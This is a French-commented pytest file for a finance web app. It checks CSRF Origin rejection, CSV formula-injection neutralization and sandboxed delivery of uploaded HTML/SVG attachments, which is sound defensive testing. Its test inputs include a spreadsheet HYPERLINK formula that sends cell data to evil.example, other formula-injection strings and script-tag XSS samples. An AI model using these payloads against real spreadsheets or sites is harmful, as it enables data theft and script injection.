"""
Écritures venues d'un autre site (CSRF) : refusées quand l'en-tête Origin est étranger.
Voir docs/security-review-2026-12.md (M3).
"""
from fastapi.testclient import TestClient

from app.main import app

client = TestClient(app)

# Route d'écriture sans corps JSON : celle qu'une page piégée pouvait viser. Elle ne modifie rien si
# l'appel passe (verrouiller la session PIN), ce qui permet de tester sans toucher aux données.
WRITE_PATH = "/api/profiles/lock"


def _post(headers):
    return client.post(WRITE_PATH, headers=headers)


def test_foreign_origin_is_refused():
    res = _post({"Origin": "https://evil.example"})
    assert res.status_code == 403


def test_null_origin_is_refused():
    # Page ouverte depuis un fichier local ou une iframe isolée
    res = _post({"Origin": "null"})
    assert res.status_code == 403


def test_foreign_origin_refused_on_loopback_host():
    res = client.post(WRITE_PATH, headers={"Origin": "https://evil.example", "Host": "127.0.0.1:8434"})
    assert res.status_code == 403


def test_foreign_origin_refused_on_upload():
    res = client.post(
        "/api/upload",
        headers={"Origin": "https://evil.example"},
        files={"file": ("x.txt", b"x", "text/plain")},
    )
    assert res.status_code == 403


def test_no_origin_passes():
    # Clients hors navigateur (scripts, appli Windows côté Rust, tests)
    assert _post({}).status_code != 403


def test_app_origins_pass():
    for origin in ("http://127.0.0.1:8434", "http://localhost", "capacitor://localhost",
                   "https://tauri.localhost"):
        assert _post({"Origin": origin}).status_code != 403, origin


def test_same_host_as_server_passes():
    # Instance Docker derrière un proxy inverse avec son propre nom (SESTERIX_ALLOWED_HOSTS)
    res = client.post(WRITE_PATH, headers={"Origin": "https://money.example.com", "Host": "money.example.com"})
    assert res.status_code != 403


def test_forwarded_host_passes():
    res = client.post(WRITE_PATH, headers={
        "Origin": "https://money.example.com", "Host": "10.0.0.20:8434", "X-Forwarded-Host": "money.example.com",
    })
    assert res.status_code != 403


def test_reads_are_not_affected():
    res = client.get("/api/health", headers={"Origin": "https://evil.example"})
    assert res.status_code == 200


# ── Export CSV : pas de formule active (M5) ─────────────────────────
from app.utils.csv_formula import neutralize_formula, restore_formula_text


def test_formula_cells_are_neutralized_and_restored():
    for label in ('=HYPERLINK("https://evil.example/?"&A1;"Refund")', "+33 cmd", "-2+3", "@SUM(A1)", "\tX"):
        exported = neutralize_formula(label)
        assert exported.startswith("'")
        assert restore_formula_text(exported) == label


def test_ordinary_cells_are_untouched():
    for value in ("CB CARREFOUR", "'quoted", "", None, 12.5):
        assert neutralize_formula(value) == value
        assert restore_formula_text(value) == value


# ── Pièces jointes : pas de page HTML active (M1) ───────────────────
def _uploaded(name, content):
    res = client.post("/api/upload", files={"file": (name, content, "application/octet-stream")})
    assert res.status_code == 200
    return res.json()["path"]


def test_html_attachment_is_downloaded_and_sandboxed():
    res = client.get(_uploaded("receipt.html", b"<script>alert(1)</script>"))
    assert res.status_code == 200
    assert res.headers["content-disposition"].startswith("attachment")
    assert "sandbox" in res.headers["content-security-policy"]
    assert res.headers["x-content-type-options"] == "nosniff"


def test_svg_attachment_is_downloaded():
    res = client.get(_uploaded("receipt.svg", b"<svg xmlns='http://www.w3.org/2000/svg'><script>alert(1)</script></svg>"))
    assert res.headers["content-disposition"].startswith("attachment")


def test_image_and_pdf_attachments_still_display():
    for name in ("receipt.png", "receipt.pdf", "RECEIPT.JPG"):
        res = client.get(_uploaded(name, b"fake"))
        assert res.status_code == 200
        assert "content-disposition" not in res.headers, name
        assert res.headers["x-content-type-options"] == "nosniff"
